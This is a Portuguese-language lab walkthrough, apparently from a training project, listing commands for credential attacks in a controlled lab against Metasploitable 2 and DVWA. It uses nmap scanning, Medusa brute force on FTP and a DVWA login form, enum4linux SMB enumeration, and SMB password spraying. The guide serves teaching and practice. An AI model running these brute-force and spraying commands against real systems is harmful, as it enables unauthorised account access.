# Comandos e Passo a Passo – Ataques com Medusa

Este arquivo documenta todos os comandos utilizados durante a execução dos ataques simulados utilizando Kali Linux, Medusa, Metasploitable 2 e DVWA.

⚠️ **Uso exclusivamente educacional e em ambiente controlado.**

## Preparação do Ambiente

### Metasploitable 2

* Ligar a VM
* Localizar o **IP Address** com:

```bash
ifconfig
```

* Anotar o IP e manter a máquina ligada

### Kali Linux

* Ligar a VM
* Conferir conectividade com o alvo:

```bash
ping -c 4 <IP_DO_ALVO>
```

## 1️⃣ Identificação de Portas Vulneráveis

```bash
nmap -sV -p 21,22,80,445,139 <IP_DO_ALVO>
```

* Analisar serviços e versões
* Serviço escolhido para ataque inicial: **FTP (porta 21)**

## 2️⃣ Criação de Wordlists

### Lista de Usuários

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```

### Lista de Senhas

```bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

## 3️⃣ Ataque de Força Bruta no FTP (Medusa)

```bash
medusa -h <IP_DO_ALVO> -U users.txt -P pass.txt -M ftp -t 6
```

* Aguarde até aparecer:

```
ACCOUNT FOUND
```

## 4️⃣ Validação Manual da Credencial FTP

```bash
ftp <IP_DO_ALVO>
```

* **Name:** usuário encontrado
* **Password:** senha encontrada

## 5️⃣ Preparação do Ataque no DVWA

### Acesso ao formulário

No navegador:

```
http://<IP_DO_ALVO>/dvwa/login.php
```

* Abrir o **Inspecionar** → Aba **Network**
* Enviar login errado
* Copiar os parâmetros do **POST**

## 6️⃣ Ataque de Força Bruta no Formulário Web (DVWA)

```bash
medusa -h <IP_DO_ALVO> -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```

* Somente o **primeiro sucesso** é considerado válido

### Ver opções do módulo HTTP

```bash
medusa -M http -q
```

## 7️⃣ Enumeração de Usuários via SMB

```bash
enum4linux -a <IP_DO_ALVO> | tee enum4_output.txt
```

* Abrir o arquivo:

```bash
less enum4_output.txt
```

* Identificar usuários válidos

## 8️⃣ Criação das Wordlists para SMB

### Usuários

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
```

### Senhas

```bash
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

## 9️⃣ Password Spraying via SMB

```bash
medusa -h <IP_DO_ALVO> -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

* Testa poucas senhas em vários usuários
* Saída esperada:

```
ACCOUNT FOUND
```
#### Observações Importantes

* Este ataque ultilizou:

  * 3 usuários
  * 4 senhas
  * Total de 12 tentativas

* Com delay automático de 5 segundos entre as tentativas.


## 🔟 Validação de Acesso SMB

```bash
smbclient -L //<IP_DO_ALVO> -U msfadmin
```

* Informar a senha correta
* Caso conecte, o acesso foi validado

---

📁 Este arquivo complementa o **README.md** e serve como guia técnico dos testes realizados.